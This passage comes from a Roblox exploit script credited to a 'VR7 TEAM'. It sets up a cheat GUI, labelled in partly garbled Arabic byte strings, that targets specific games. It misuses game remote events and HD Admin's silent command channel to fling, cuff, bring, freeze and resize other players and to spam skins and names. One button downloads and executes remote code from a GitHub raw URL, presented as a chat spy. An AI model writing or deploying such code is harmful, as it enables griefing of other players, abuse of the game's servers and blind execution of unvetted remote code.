                                task.wait()
                                pcall(function()
                                    RotationAngle = RotationAngle + math.rad(60)
                                    local OffsetCFrame = CFrame.new(math.sin(RotationAngle) * 3, 0, math.cos(RotationAngle) * 3)
                                    FlingAttachment.WorldCFrame = getgenv().Look * OffsetCFrame
                                    TargetPart.CFrame = getgenv().Look * OffsetCFrame
                                    TargetPart.Velocity = getgenv().Look.LookVector * 10000
                                end)
                            end
                        end
                    end)
                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = OriginalCFrame
                end
            end
        end)
    end
    function LoadChatAlert()
        local ChatChannel = Game:GetService("TextChatService"):FindFirstChild("RBXGeneral", true)
        local ChatAlertButton = Instance.new("TextButton")
        ChatAlertButton.Name = "ChatAlert_Button"
        ChatAlertButton.Parent = GameSectionFrame
        ChatAlertButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
        ChatAlertButton.BackgroundTransparency = 0.5
        ChatAlertButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
        ChatAlertButton.BorderSizePixel = 0
        ChatAlertButton.Position = UDim2.new(0, 25, 0, 175)
        ChatAlertButton.Size = UDim2.new(0, 150, 0, 30)
        ChatAlertButton.Font = Enum.Font.Oswald
        if ChatChannel then
            ChatAlertButton.Text = "\239\191\189\216\172\216\179\216\179 \216\167\217\132\216\177\216\179\216\167\216\166\217\132"
        else
            ChatAlertButton.Text = "\239\191\189\217\134\216\168\217\138\217\135 \216\167\217\132\216\175\216\177\216\175\216\180\216\169 "
        end
        ChatAlertButton.TextColor3 = Color3.fromRGB(0, 0, 0)
        ChatAlertButton.TextScaled = true
        ChatAlertButton.TextSize = 14
        ChatAlertButton.TextWrapped = true
        CreateClicker(ChatAlertButton)
        ChatAlertButton.MouseButton1Click:Connect(function()
            if ChatChannel then
                Loadstring(Game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Chat%20Spy"))()
            else
                Send("hello                                                                                                              You must wait before sending another message.")
            end
        end)
    end
    SendNotify("System VR7", "Script developed by V R 7 TEAM - Discord in your clipboard", 10)
    if game.PlaceId ~= 17723040340 then
        if game.PlaceId ~= 11379739543 then
            if game.PlaceId ~= 6165420832 then
                if game.CreatorId ~= 9642354 then
                    if game.PlaceId ~= 14201103742 then
                        if game.PlaceId == 11161846807 or game.PlaceId == 10661039325 then
                            SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                            getgenv().RainbowGui = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\168\216\167\217\133 \216\179\217\131\217\134\216\167\216\170", UDim2.new(0, 25, 0, 225), "\239\191\189\216\167\217\132\217\138\216\169 \216\177\217\136\216\168", 0)
                            getgenv().RainbowToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\168\216\167\217\133 \216\167\216\179\217\133\216\167\216\161", UDim2.new(0, 210, 0, 225), "\239\191\189\216\167\217\132\217\138\216\169 \216\177\217\136\216\168", 0)
                            getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\217\133\217\138 \216\167\217\132\217\134\216\167\216\179", UDim2.new(0, 210, 0, 275), "\239\191\189\216\173\216\170\216\167\216\172 \217\131\217\132\216\168\216\180\216\169", 0)
                            getgenv().SpamSkinsButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\173\216\168 \216\167\217\132\217\134\216\167\216\179", UDim2.new(0, 25, 0, 275), "\239\191\189\216\173\216\170\216\167\216\172 \217\131\217\132\216\168\216\180\216\169", 0)
                            getgenv().ToggleButton = CreateButtonWithText(TargetSectionFrame, "Bring_People", "\239\191\189\216\173\216\168", UDim2.new(0, 25, 0, 450), "\239\191\189\216\167\217\132\217\138\216\169 \216\177\217\136\216\168", 0)
                            getgenv().BringPeopleButton = CreateButtonWithText(TargetSectionFrame, "Freeze_People", "\239\191\189\216\172\217\133\217\138\216\175", UDim2.new(0, 210, 0, 450), "\239\191\189\216\167\217\132\217\138\216\169 \216\177\217\136\216\168", 0)
                            getgenv().FreezePeopleButton = CreateButtonWithText(GameSectionFrame, "Change_Skins", "\239\191\189\216\186\217\138\217\138\216\177 \216\179\217\131\217\134\216\167\216\170 \216\167\217\132\217\130\216\177\217\138\216\168\217\138\217\134", UDim2.new(0, 25, 0, 375), "\239\191\189\216\173\216\170\216\167\216\172 \216\167\216\175\217\133\217\134", 0)
                            getgenv().ChangeSkinsButton = CreateButtonWithText(GameSectionFrame, "Change_Size", "\239\191\189\217\131\216\168\217\138\216\177 \216\167\217\132\217\130\216\177\217\138\216\168\217\138\217\134", UDim2.new(0, 25, 0, 325), "\239\191\189\216\173\216\170\216\167\216\172 \216\167\216\175\217\133\217\134", 0)
                            getgenv().SoundSkinButton = CreateButtonWithText(GameSectionFrame, "Sound_Skin", "\239\191\189\217\131\217\134 \217\138\216\183\217\132\216\185 \216\181\217\136\216\170", UDim2.new(0, 210, 0, 325), "\239\191\189\216\167\217\132\217\138\216\169 \216\177\217\136\216\168", 0)
                            TargetSectionFrame.CanvasSize = UDim2.new(0, 0, 1.5, 0)
                            GameSectionFrame.CanvasSize = UDim2.new(0, 0, 1.2, 0)
                            getgenv().RainbowGui.ToggleButton.MouseButton1Click:Connect(function()
                                ChangeToggleColor(getgenv().RainbowGui.ToggleButton)
                                if getgenv().RainbowGui.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                    getgenv().LoopSkins = false
                                else
                                    getgenv().LoopSkins = true
                                    local SkinSoundIds = {3698980491,2482733262,4869908886,4829727233,3924330309,4963378099,5749595748,2486880286,5121802170,5571034904,2534925226,1908093843,1695074412,1001234444,2738295433,5007493214,3536612888,1924926487,5496525496,2734003720,535060401,3438246078,1503840840,1758848324,2494484367,1650713618,2038507143,1908533564,4981871124,3073976304,5867473710,1916876322,2460301218,475746173,3639544277,3395753168,3808354214,2318056116,7209132441,2595935730,66756597,2679721697,2050045875,2519670708,4235194382,3370593985,3620080414,2326191112,4956722605,1909916296,3314864649,2769746902,3704061128,3420661127,4699448973,4367063405,2758912697,2466468896,4734115317,2958617249,4834192573,5801021621,5626658182,4132839307,3218124495,4913090478,2452744987,2717570627,2479596912,4434189877,5411206081,3336172524,3335431880,2972884772,2771050226,3104193443,5232644719,4523866249,2619852340,3620729767,4803684054,5788731598,5357265092,2492437352,3017468200,4306262070,5868233200,4651664513,2955607544,1737946288,4451747675,3776677463,4502110305,5592637934,4591920267,5535903380,2266109788,4464471813,2600387006,2293539872,5479968451,3779259507,4020790582,3382742043,1991672777,5490972740,4367063405,2269923272,5713102512,2439951362,5750361112,1961352360,2546737188,1965234677,6232896470,5556309052,1945827451,2266109788,2220018722,2457573632,3250313747,4102506593,4800228003,5065586685,3219301469,5750361112,4758186111,5761622248,6156494691,4126309364,1548625484,2550030807,5434878393,5301581025,3104193443,5704844718,3620729767,1857997074,2519711707,5720381635,2204027528,3276420293,3643204820,3247414642,2209338035,3620729767,5092277391,3747668036,4338261710,5769829905,2512573032,4522837151,2428159367,5623922812,5516227749,4061510807,4016126804,2619852340,5828073482,5623922812,4625752819}
                                    while getgenv().LoopSkins and task.wait() do
                                        local SkinIterator, CurrentSkinIndex, CurrentIndex = ipairs(SkinSoundIds)
                                        local LoopCounter = 0
                                        while true do
                                            local CharacterInstance
                                            CurrentIndex, CharacterInstance = SkinIterator(CurrentSkinIndex, CurrentIndex)
                                            if CurrentIndex == nil or not getgenv().LoopSkins then
                                                break
                                            end
                                            task.wait(0.2)
                                            LoopCounter = LoopCounter + 1
                                            if LoopCounter >= 25 then
                                                Game.ReplicatedStorage.PrivateCommands.Char:FireServer(1681347188)
                                                wait(2.5)
                                                if not getgenv().LoopSkins then
                                                    break
                                                end
                                                LoopCounter = 0
                                            end
                                            Game.ReplicatedStorage.PrivateCommands.Char:FireServer(CharacterInstance)
                                        end
                                    end
                                end
                            end)
                            getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                if FiresignalAvailable then
                                    ChangeToggleColor(getgenv().RainbowToggleButton.ToggleButton)
                                    local GuiButton = Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.ChangeName
                                    local NameInputBox = Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.Input
                                    local ColorPalette = {
                                        "\239\191\189\217\132\217\138 \217\130\216\175\216\167\217\133\217\138 \217\136\216\181\216\174",
                                        "\239\191\189\217\134\216\167 \216\185\217\133\217\131",
                                        "\239\191\189\216\167\216\172 \216\177\216\167\216\179\217\131",
                                        "\239\191\189\217\134\216\185\216\167\217\132\217\138 \216\180\216\167\217\132\217\138\216\169 \216\177\217\136\216\168",
                                        "\239\191\189\217\131\216\167\217\129\216\173\216\169 \216\167\217\132\216\177\217\136\217\132",
                                        "\239\191\189\216\167\216\186\216\183\217\135\217\133\239\191\189\239\191\189\239\191\189\239\191\189\239\191\189\239\191\189",
                                        "\239\191\189\216\174\216\177\217\138\216\168 \216\185\217\132\217\137 \216\167\217\132\216\177\217\136\217\132",
                                        "\239\191\189\217\134\216\185\216\167\217\132\217\138 \216\181\216\167\216\173\216\168 \216\167\217\132\217\133\216\167\216\168 \217\136\217\133\216\180\216\177\217\129\217\138\217\134\217\135",
                                        "\239\191\189\217\129\216\182\217\132 \217\135\216\167\217\131 \216\167\217\138\217\129\217\136\217\134 \216\167\216\174\216\170\216\181\216\167\216\177\217\135 \216\175\216\179\217\131\217\136\216\177\216\175 vr7",
                                        "\239\191\189\216\172\217\132\217\138 \217\129\217\138\217\131",
                                        "\239\191\189\217\132\216\167 \216\167\217\134\216\168\216\173",
                                        "\239\191\189\217\132\217\138\217\131 \217\133\216\182\216\186\217\136\216\183 \217\133\217\134\217\138",
                                        "\239\191\189\216\178 \216\167\217\133\217\135\216\167 \216\168\216\179",
                                        "\239\191\189\217\132\217\138 \217\130\216\175\216\167\217\133\217\138 \217\131\217\132\216\168",
                                        "\239\191\189\217\134\216\185\216\167\217\132\217\138 \217\131\217\132 \216\167\217\132\217\138 \216\182\216\167\216\186\216\183\217\135\217\133 \226\156\140\239\184\143",
                                        "VR7 \216\185\217\133\217\131",
                                        "\239\191\189\217\134\216\167 \217\129\216\173\217\132 \216\167\217\132\217\133\216\167\216\168",
                                        "\239\191\189\217\134\216\168\216\185 \216\167\217\132\217\133\216\177\216\172\217\132\217\135 \217\135\217\134\216\167"
                                    }
                                    while getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) and task.wait(5) do
                                        local SelectedColor = ColorPalette[math.random(1, # ColorPalette)]
                                        local RandomColorIndex = math.random(1, # Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.Colors:GetChildren())
                                        NameInputBox.Text = SelectedColor
                                        local ColorIterator, ColorIndex, FrameIndex = ipairs(Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.Colors:GetChildren())
                                        while true do
                                            local FrameInstance
                                            FrameIndex, FrameInstance = ColorIterator(ColorIndex, FrameIndex)
                                            if FrameIndex == nil then
                                                break
                                            end
                                            if FrameIndex == RandomColorIndex and FrameInstance:IsA("Frame") then
                                                firesignal(FrameInstance.HitBox.MouseButton1Click)
                                                break
                                            end
                                        end
                                        firesignal(GuiButton.MouseButton1Click)
                                        if Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.HiddenCommands.Visible then
                                            Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.HiddenCommands.Visible = false
                                        end
                                    end
                                else
                                    SendNotify("System VR7", "\239\191\189\217\132\216\167\216\179\217\129 \216\167\217\132\217\135\216\167\217\131 \216\167\217\132\217\138 \216\170\216\179\216\170\216\174\216\175\217\133\216\169 \217\132\216\167\217\138\216\175\216\185\217\133 \217\135\217\132 \217\133\217\138\216\178\216\169", 5)
                                end
                            end)
                            getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                if GetCuff() then
                                    ChangeToggleColor(getgenv().ToggleButton.ToggleButton)
                                    if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                        getgenv().Cuff = {
                                            Bring = false,
                                            Throw = false
                                        }
                                    else
                                        if getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                            getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                                            getgenv().Cuff = {
                                                Bring = false,
                                                Throw = false
                                            }
                                            wait(1)
                                        end
                                        getgenv().Cuff = {
                                            Bring = true,
                                            Throw = true
                                        }
                                        Cuffbring()
                                    end
                                else
                                    Game:GetService("StarterGui"):SetCore("SendNotification", {
                                        Title = "System VR7",
                                        Text = "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169",
                                        Duration = 5
                                    })
                                end
                            end)
                            getgenv().SpamSkinsButton.ToggleButton.MouseButton1Click:Connect(function()
                                if GetCuff() then
                                    ChangeToggleColor(getgenv().SpamSkinsButton.ToggleButton)
                                    if getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                        getgenv().Cuff = {
                                            Bring = false,
                                            Throw = false
                                        }
                                    else
                                        if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                            getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                                            getgenv().Cuff = {
                                                Bring = false,
                                                Throw = false
                                            }
                                            wait(1)
                                        end
                                        getgenv().Cuff = {
                                            Bring = true,
                                            Throw = false
                                        }
                                        Cuffbring()
                                    end
                                else
                                    Game:GetService("StarterGui"):SetCore("SendNotification", {
                                        Title = "System VR7",
                                        Text = "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169",
                                        Duration = 5
                                    })
                                end
                            end)
                            getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                pcall(function()
                                    if TargetPlayerName ~= nil then
                                        local CuffTool = GetCuff()
                                        if not CuffTool then
                                            SendNotify("System VR7", "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169", 5)
                                            return
                                        end
                                        if PlayersService[TargetPlayerName].Character.UpperTorso.Anchored then
                                            SendNotify("System VR7", "\239\191\189\217\132\216\167\216\185\216\168 \217\133\216\170\216\172\217\133\216\175 \216\167\217\136 \217\133\217\131\217\132\216\168\216\180 \216\168\217\132 \216\167\216\179\216\167\216\179", 5)
                                            return
                                        end
                                        if CuffTool and CuffTool.Parent == Game.Players.LocalPlayer.Backpack then
                                            CuffTool.Parent = Game.Players.LocalPlayer.Character
                                        end
                                        wait()
                                        CuffTool.RemoteEvent:FireServer(PlayersService[TargetPlayerName].Character.HumanoidRootPart, "Cuff")
                                        wait(0.2)
                                        CuffTool.RemoteEvent:FireServer(PlayersService[TargetPlayerName].Character.HumanoidRootPart, "Cuff")
                                    end
                                end)
                            end)
                            getgenv().BringPeopleButton.ToggleButton.MouseButton1Click:Connect(function()
                                pcall(function()
                                    if TargetPlayerName ~= nil then
                                        local CuffTool = GetCuff()
                                        if not CuffTool then
                                            SendNotify("System VR7", "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169", 5)
                                            return
                                        end
                                        if PlayersService[TargetPlayerName].Character.UpperTorso.Anchored then
                                            SendNotify("System VR7", "\239\191\189\217\132\216\167\216\185\216\168 \217\133\216\170\216\172\217\133\216\175 \216\167\217\136 \217\133\217\131\217\132\216\168\216\180 \216\168\217\132 \216\167\216\179\216\167\216\179", 5)
                                            return
                                        end
                                        if CuffTool and CuffTool.Parent == Game.Players.LocalPlayer.Backpack then
                                            CuffTool.Parent = Game.Players.LocalPlayer.Character
                                        end
                                        CuffTool.RemoteEvent:FireServer(PlayersService[TargetPlayerName].Character.HumanoidRootPart, "Cuff")
                                        wait(0.01)
                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(Prefix .. "Char me 40")
                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(Prefix .. "unchar")
                                    end
                                end)
                            end)
                            getgenv().FreezePeopleButton.ToggleButton.MouseButton1Click:Connect(function()
                                pcall(function()
                                    local NearbyPlayers = GetNearPlayers(Game.Players.LocalPlayer, 15)
                                    local NextPlayerPair, PlayerKey, CurrentIndex = pairs(NearbyPlayers)
                                    while true do
                                        local CurrentValue
                                        CurrentIndex, CurrentValue = NextPlayerPair(PlayerKey, CurrentIndex)
                                        if CurrentIndex == nil then
                                            break
                                        end
                                        task.wait()
                                        local AdminInterface = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(AdminInterface .. "Char " .. CurrentValue.Name .. " MachoStever1014")
                                    end
                                end)
                            end)
                            getgenv().ChangeSkinsButton.ToggleButton.MouseButton1Click:Connect(function()
                                pcall(function()
                                    local NearbyPlayers = GetNearPlayers(Game.Players.LocalPlayer, 15)
                                    local PlayerIterator, PlayerTable, PlayerIndex = pairs(NearbyPlayers)
                                    while true do
                                        local PlayerValue
                                        PlayerIndex, PlayerValue = PlayerIterator(PlayerTable, PlayerIndex)
                                        if PlayerIndex == nil then
                                            break
                                        end
                                        task.wait()
                                        local SettingsElement = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                        Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(SettingsElement .. "Size " .. PlayerValue.Name .. " 3")
                                    end
                                end)
                            end)
                            getgenv().SoundSkinButton.ToggleButton.MouseButton1Click:Connect(function()
                                pcall(function()
                                    local HdAdminSettingsFrame = Game:GetService("Players").LocalPlayer.PlayerGui:WaitForChild("HDAdminInterface").MainFrame.Pages.Settings.Custom["AE1 Prefix"].SettingValue.TextBox.Text
                                    Game:GetService("ReplicatedStorage"):WaitForChild("HDAdminHDClient"):WaitForChild("Signals"):WaitForChild("RequestCommandSilent"):InvokeServer(HdAdminSettingsFrame .. "Char me MachoStever1014")
                                end)
                            end)
                            LoadChatAlert()
                        elseif game.PlaceId ~= 12123568130 then
                            if game.PlaceId ~= 4924922222 then
                                if game.PlaceId ~= 11984550654 then
                                    if game.PlaceId ~= 335760407 then
                                        if game.PlaceId == 1575090225 or (game.PlaceId == 17119254036 or (game.PlaceId == 1572173983 or game.PlaceId == 16707694629)) then
                                            SendNotify("\239\191\189\217\132\216\167\216\173\216\184\216\169", "\239\191\189\216\176\216\167 \216\167\217\132\217\133\216\167\216\168 \217\133\216\175\216\185\217\136\217\133 \217\133\217\134 \216\167\217\132\216\179\217\131\216\177\216\168\216\170 \216\170\217\136\216\172\216\175 \217\133\217\138\216\178\216\167\216\170 \216\174\216\167\216\181\217\135 \216\168\217\132\217\133\216\167\216\168", 5)
                                            getgenv().RainbowToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\179\217\133\216\167\216\161 \216\185\216\180\217\136\216\167\216\166\217\138\216\169", UDim2.new(0, 210, 0, 225), "\239\191\189\216\167\217\132\217\138\216\169 \217\133\216\173\217\133\216\175", 0)
                                            getgenv().ToggleButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\217\133\217\138 \216\167\217\132\217\134\216\167\216\179", UDim2.new(0, 25, 0, 225), "\239\191\189\217\132\217\138\217\135\216\167 \216\168\216\167\217\134\216\175", 0)
                                            getgenv().SpamSkinsButton = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\173\216\168 \216\167\217\132\217\134\216\167\216\179", UDim2.new(0, 25, 0, 275), "\239\191\189\217\132\217\138\217\135\216\167 \216\168\216\167\217\134\216\175", 0)
                                            getgenv().ToggleButton = CreateButtonWithText(TargetSectionFrame, "Bring_People", "\239\191\189\216\173\216\168", UDim2.new(0, 25, 0, 450), "\239\191\189\216\167\217\132\217\138\216\169 \217\133\216\173\217\133\216\175", 0)
                                            getgenv().BringPeopleButton = CreateButtonWithText(TargetSectionFrame, "Freeze_People", "\239\191\189\216\172\217\133\217\138\216\175", UDim2.new(0, 210, 0, 450), "\239\191\189\216\167\217\132\217\138\216\169 \217\133\216\173\217\133\216\175", 0)
                                            getgenv().FreezePeopleButton = CreateButtonWithText(GameSectionFrame, "Change_Skins", "\239\191\189\216\186\217\138\217\138\216\177 \216\179\217\131\217\134\216\167\216\170 \216\167\217\132\217\130\216\177\217\138\216\168\217\138\217\134", UDim2.new(0, 25, 0, 375), "\239\191\189\216\173\216\170\216\167\216\172 \216\167\216\175\217\133\217\134", 0)
                                            getgenv().ChangeSkinsButton = CreateButtonWithText(GameSectionFrame, "Change_Size", "\239\191\189\217\131\216\168\217\138\216\177 \216\167\217\132\217\130\216\177\217\138\216\168\217\138\217\134", UDim2.new(0, 25, 0, 325), "\239\191\189\216\173\216\170\216\167\216\172 \216\167\216\175\217\133\217\134", 0)
                                            getgenv().ToggleColorChanger = CreateButtonWithText(GameSectionFrame, "Spam_Skins", "\239\191\189\216\182\216\167\216\175 \217\131\217\132\216\168\216\180\216\169", UDim2.new(0, 210, 0, 275), "\239\191\189\216\167\217\132\217\138\217\135 \217\133\216\173\217\133\216\175", 0)
                                            getgenv().SoundSkinButton = CreateButtonWithText(GameSectionFrame, "Sound_Skin", "\239\191\189\217\131\217\134 \217\138\216\183\217\132\216\185 \216\181\217\136\216\170", UDim2.new(0, 210, 0, 325), "\239\191\189\216\167\217\132\217\138\217\135 \217\133\216\173\217\133\216\175", 0)
                                            TargetSectionFrame.CanvasSize = UDim2.new(0, 0, 1.5, 0)
                                            GameSectionFrame.CanvasSize = UDim2.new(0, 0, 1.2, 0)
                                            getgenv().RainbowToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                                if FiresignalAvailable then
                                                    ChangeToggleColor(getgenv().RainbowToggleButton.ToggleButton)
                                                    local HiddenCommandsVisibility = {
                                                        "\239\191\189\217\132\217\138 \217\130\216\175\216\167\217\133\217\138 \217\136\216\181\216\174",
                                                        "\239\191\189\217\135\217\138\217\134\217\131",
                                                        "\239\191\189\217\130\216\178 \216\168\216\179",
                                                        "\239\191\189\217\134\216\167 \216\185\217\133\217\131",
                                                        "\239\191\189\217\138\216\167\217\131\217\131\217\133",
                                                        "\239\191\189\216\167\216\172 \216\177\216\167\216\179\217\131",
                                                        "\239\191\189\217\134\216\185\216\167\217\132\217\138 \216\180\216\167\217\132\217\138\216\169 \217\133\216\173\217\133\216\175",
                                                        "\239\191\189\217\131\216\167\217\129\216\173\216\169 \216\167\217\132\216\177\217\136\217\132",
                                                        "\239\191\189\216\167\216\186\216\183\217\135\217\133\239\191\189\239\191\189\239\191\189\239\191\189\239\191\189\239\191\189",
                                                        "\239\191\189\216\174\216\177\217\138\216\168 \216\185\217\132\217\137 \216\167\217\132\216\177\217\136\217\132",
                                                        "\239\191\189\217\134\216\185\216\167\217\132\217\138 \216\181\216\167\216\173\216\168 \216\167\217\132\217\133\216\167\216\168 \217\136\217\133\216\180\216\177\217\129\217\138\217\134\217\135",
                                                        "\239\191\189\216\172\217\132\217\138 \217\129\217\138\217\131",
                                                        "\239\191\189\217\132\216\167 \216\167\217\134\216\168\216\173",
                                                        "\239\191\189\217\132\217\138\217\131 \217\133\216\182\216\186\217\136\216\183 \217\133\217\134\217\138",
                                                        "\239\191\189\216\178 \216\167\217\133\217\135\216\167 \216\168\216\179",
                                                        "\239\191\189\217\132\217\138 \217\130\216\175\216\167\217\133\217\138 \217\131\217\132\216\168",
                                                        "\239\191\189\217\134\216\185\216\167\217\132\217\138 \217\131\217\132 \216\167\217\132\217\138 \216\182\216\167\216\186\216\183\217\135\217\133 \226\156\140\239\184\143",
                                                        "\239\191\189\217\134\216\167 \217\129\216\173\217\132 \216\167\217\132\217\133\216\167\216\168",
                                                        "\239\191\189\217\134\216\168\216\185 \216\167\217\132\217\133\216\177\216\172\217\132\217\135 \217\135\217\134\216\167"
                                                    }
                                                    local ChangeNameButton = Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.ChangeName
                                                    local ChangeNameButton = Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.Input
                                                    if getgenv().RainbowToggleButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                                        getgenv().ChangeName = false
                                                    else
                                                        getgenv().ChangeName = true
                                                        while getgenv().ChangeName do
                                                            Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.HiddenCommands.Visible = false
                                                            ChangeNameButton.Text = HiddenCommandsVisibility[math.random(1, # HiddenCommandsVisibility)]
                                                            if not Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.Colors.Bluelight.HitBox:FindFirstChild("UIStroke") then
                                                                firesignal(Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.Title.Colors.Bluelight.HitBox.MouseButton1Click)
                                                            end
                                                            firesignal(ChangeNameButton.MouseButton1Click)
                                                            Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.HiddenCommands.Visible = false
                                                            task.wait(10)
                                                            Game:GetService("Players").LocalPlayer.PlayerGui.ScreenGui.HiddenCommands.Visible = false
                                                        end
                                                        SendNotify("System VR7", "\239\191\189\217\132\216\167\216\173\216\184\216\169 \216\167\216\176\216\167 \216\167\217\132\216\167\216\179\217\133 \217\133\216\185\217\132\217\130 \217\135\216\167\216\176 \217\130\217\132\216\170\216\180 \217\133\217\134 \216\167\217\132\217\133\216\167\216\168", 5)
                                                    end
                                                else
                                                    SendNotify("System VR7", "\239\191\189\217\132\216\167\216\179\217\129 \216\167\217\132\217\135\216\167\217\131 \216\167\217\132\217\138 \216\170\216\179\216\170\216\174\216\175\217\133\216\169 \217\132\216\167\217\138\216\175\216\185\217\133 \217\135\217\132 \217\133\217\138\216\178\216\169", 5)
                                                end
                                            end)
                                            getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                                if GetCuff() then
                                                    ChangeToggleColor(getgenv().ToggleButton.ToggleButton)
                                                    if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                                        getgenv().Cuff = {
                                                            Bring = false,
                                                            Throw = false
                                                        }
                                                    else
                                                        if getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                                            getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                                                            getgenv().Cuff = {
                                                                Bring = false,
                                                                Throw = false
                                                            }
                                                            wait(1)
                                                        end
                                                        getgenv().Cuff = {
                                                            Bring = true,
                                                            Throw = true
                                                        }
                                                        Cuffbring()
                                                    end
                                                else
                                                    Game:GetService("StarterGui"):SetCore("SendNotification", {
                                                        Title = "System VR7",
                                                        Text = "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169",
                                                        Duration = 5
                                                    })
                                                end
                                            end)
                                            getgenv().SpamSkinsButton.ToggleButton.MouseButton1Click:Connect(function()
                                                if GetCuff() then
                                                    ChangeToggleColor(getgenv().SpamSkinsButton.ToggleButton)
                                                    if getgenv().SpamSkinsButton.ToggleButton.Ticket_Asset.ImageColor3 ~= Color3.fromRGB(0, 255, 0) then
                                                        getgenv().Cuff = {
                                                            Bring = false,
                                                            Throw = false
                                                        }
                                                    else
                                                        if getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 == Color3.fromRGB(0, 255, 0) then
                                                            getgenv().ToggleButton.ToggleButton.Ticket_Asset.ImageColor3 = Color3.fromRGB(255, 0, 0)
                                                            getgenv().Cuff = {
                                                                Bring = false,
                                                                Throw = false
                                                            }
                                                            wait(1)
                                                        end
                                                        getgenv().Cuff = {
                                                            Bring = true,
                                                            Throw = false
                                                        }
                                                        Cuffbring()
                                                    end
                                                else
                                                    Game:GetService("StarterGui"):SetCore("SendNotification", {
                                                        Title = "System VR7",
                                                        Text = "\239\191\189\216\167\216\178\217\133 \217\138\217\131\217\136\217\134 \217\133\216\185\217\131 \217\131\217\132\216\168\216\180\216\169",
                                                        Duration = 5
                                                    })
                                                end
                                            end)
                                            getgenv().ToggleButton.ToggleButton.MouseButton1Click:Connect(function()
                                                pcall(function()
                                                    if TargetPlayerName ~= nil then
                                                        local CuffTool = GetCuff()
                                                        if not CuffTool then
